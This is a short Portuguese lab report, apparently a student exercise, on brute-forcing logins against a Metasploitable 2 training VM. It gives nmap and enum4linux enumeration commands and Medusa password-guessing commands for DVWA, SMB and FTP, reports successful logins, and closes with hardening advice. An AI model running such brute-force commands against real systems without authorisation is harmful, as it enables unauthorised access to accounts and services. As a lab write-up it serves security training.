# Relatório de Testes - Metasploitable 2 
* aviso: foi ultilizado IA na formatação, pois n tenho experiencia com github
* Alvo: 192.168.56.101 (ambiente de laboratório Metasploitable 2)

## 1. Wordlists usadas
Para os testes de login, usei duas listas simples de texto:
* users.txt: com 5 possíveis nomes de usuário.
* pass.txt: com 5 possíveis senhas.

Usei essas mesmas duas listas em todos os serviços testados.

## 2. Comandos utilizados
Primeiro, verifiquei quais serviços estavam rodando no alvo e enumerei informações do sistema:
* nmap -sV 192.168.56.101 (para ver os serviços e versões abertos)
* enum4linux 192.168.56.101 | tee registro_enum (para coletar informações via SMB e salvar o resultado no arquivo registro_enum)

Depois, usei a ferramenta Medusa para testar os logins:
* Site (DVWA):
  medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http -m http://192.168.56.101/dvwa/login.php -m AUTH:BASIC -t 4
* SMB:
  medusa -h 192.168.56.101 -U users.txt -P pass.txt -M smbnt -t 2 -T 50
* FTP:
  medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp

## 3. Resultados e validação dos acessos
Com as listas testadas, consegui entrar em todos os serviços avaliados:
* Site (DVWA): O login funcionou e fui redirecionado direto para o painel de administrador.
* FTP: Consegui descobrir um login válido
* SMB / SMTP: Também consegui acesso com credenciais válidas.

## 4. Como corrigir (recomendações)
* Trocar senhas simples ou padrão por senhas mais fortes e diferentes em cada serviço.
* Limitar a quantidade de tentativas de login seguidas para evitar ataques de força bruta.
* Desativar serviços que não precisam ficar ligados e evitar o uso de FTP comum.
* Restringir quem pode acessar esses serviços usando firewall e ativar verificação em duas etapas onde for possível.
